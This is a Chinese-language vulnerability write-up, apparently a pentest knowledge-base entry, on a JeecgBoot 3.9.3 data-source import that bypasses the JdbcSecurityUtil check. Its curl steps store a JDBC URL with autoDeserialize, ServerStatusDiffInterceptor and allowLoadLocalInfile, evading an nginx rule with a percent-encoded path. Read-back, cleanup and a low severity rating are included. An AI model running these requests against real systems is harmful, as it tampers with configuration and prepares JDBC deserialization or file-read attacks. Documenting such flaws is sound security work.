# JeecgBoot 3.9.3 数据源导入绕过 JdbcSecurityUtil

## 一句话
`/sys/dataSource/add` 会用 JdbcSecurityUtil 拒绝含 `allowLoadLocalInfile` / `autoDeserialize` /
`queryInterceptors` 的 JDBC URL，但 `/sys/dataSource/importExcel` 完全不调这个校验、也不试连，
只做 `importDataSources()` → `save()`，于是同一份危险 URL 能原样落进 `sys_data_source`。

## 前置条件
1. 目标 JeecgBoot 3.x / Pro（本例 3.9.3），API 前缀 `/jeecgboot`（从 `/_app.config.js` 的 `VITE_GLOB_API_URL` 取，别猜 `/jeecg-boot`）。
2. 一枚有效登录会话，且具备 `system:dataSource:import` 权限（admin 角色最省事）。
3. 一个与 `GET /sys/dataSource/exportXls` 导出件同构的 xlsx：
   - 第 1~2 行：合并单元格标题（照抄导出件的写法即可）
   - 第 3 行：表头 —— 数据源编码 / 名称 / 备注 / 数据库类型 / 驱动类 / 数据源地址 / 数据库名称 / 用户名 / 所属部门
   - 第 4 行：数据行（`dbUrl` 里塞危险参数）
4. 自建一个不存在的 `code`，结束前删掉，避免污染目标配置。

## 步骤 1 · 阳性对照（证明 add 侧校验生效）
```bash
curl -sk --noproxy '*' -X POST "https://<HOST><PREFIX>/sys/dataSource/add" \
  -H "Host: <VHOST>" -H 'Content-Type: application/json' -H "X-Access-Token: <TOKEN>" \
  -d '{"code":"qaadd001","name":"qaadd001","dbType":"mysql",
       "dbDriver":"com.mysql.cj.jdbc.Driver",
       "dbUrl":"jdbc:mysql://<MYSQL_HOST>:3306/qa?autoDeserialize=true&queryInterceptors=com.mysql.cj.jdbc.interceptors.ServerStatusDiffInterceptor&allowLoadLocalInfile=true&connectTimeout=3000",
       "dbName":"qa","dbUsername":"qa"}'
```
期望：`HTTP 200 {"code":500,"message":"操作失败：连接地址有安全风险，包含不安全参数【allowloadlocalinfile】"}`
—— 200 不代表成功，判据是业务 code。

## 步骤 2 · 导入（同一 URL，绕过校验）
```bash
# 字面路径会被前置 nginx 拦掉（本例 403 / 564B），用单字符百分号编码 + --path-as-is
curl -sk --noproxy '*' --path-as-is \
  -H "Host: <VHOST>" -H "X-Access-Token: <TOKEN>" \
  -F 'file=@ds_bypass.xlsx' \
  "https://<HOST><PREFIX>/sys/dataSource/%69mportExcel"
```
期望：`HTTP 200 {"code":200,"message":"文件导入成功！数据行数：1"}`

要点：
- `%69` = `i`。**requests / httpx 会把 `%69` 归一化回 `i`**，所以必须用 `curl --path-as-is`
  或 `http.client` 直接拼原始路径，否则永远撞 403，会误判成"没有这个接口"。
- 该 nginx 规则的确切匹配式未进一步取证（可能是对 dataSource/import 字面路径的黑名单），
  换个目标时先各自打一发 403/200 对照，别假设编码一定有效。

## 步骤 3 · 回读确认持久化（写侧绕过成立）
```bash
curl -sk --noproxy '*' -H "Host: <VHOST>" -H "X-Access-Token: <TOKEN>" \
  "https://<HOST><PREFIX>/sys/dataSource/list?code=qa_bypass001&pageNo=1&pageSize=10"
```
判据：`total=1`，且 `records[0].dbUrl` 逐字包含
`autoDeserialize=true&queryInterceptors=...ServerStatusDiffInterceptor&allowLoadLocalInfile=true`。

## 步骤 4 · 清理复原
```bash
curl -sk --noproxy '*' -X DELETE -H "Host: <VHOST>" -H "X-Access-Token: <TOKEN>" \
  "https://<HOST><PREFIX>/sys/dataSource/delete?id=<id>"
# 回 {"code":200,"message":"删除成功!"}，再按 code 回读应为 total=0
```

## 源码定位
- `SysDataSourceController.add/edit` → 调 JdbcSecurityUtil（对 dbUrl 做不安全参数黑名单）。
- `SysDataSourceController.importExcel` → 只调 `importDataSources()`；后者仅 `save()`，
  既不调 JdbcSecurityUtil，也不建连。
- 因此这是「同一份数据两条写入口校验强度不一致」的逻辑缺陷，不是某个参数的注入。

## 影响边界（别误报成 RCE）
本版本线上不存在任何按 `code` 建连的消费者：
- 无 `db_source` / `ensureRegistered` 特性（该分支源码注释日期晚于线上构建）；
- online / jmreport 模块未挂载；api-docs 里 dataSource 族只有 CRUD + `getDynamicDbSource*`；
- 三族 testConnection 叶全部 200/126B「路径不存在」，配置读取 0.2s 内原样回 URL（不建连）。
详见 kb#43611（JDBC 注入轴判死）与 kb#50336（ds 参数不路由 sys_data_source）。
所以本条目定 **low**：安全校验绕过 + 配置完整性破坏 + 潜在 JDBC 注入面；
只有确认存在建连消费者时，才讨论 autoDeserialize / allowLoadLocalInfile 的实际利用。
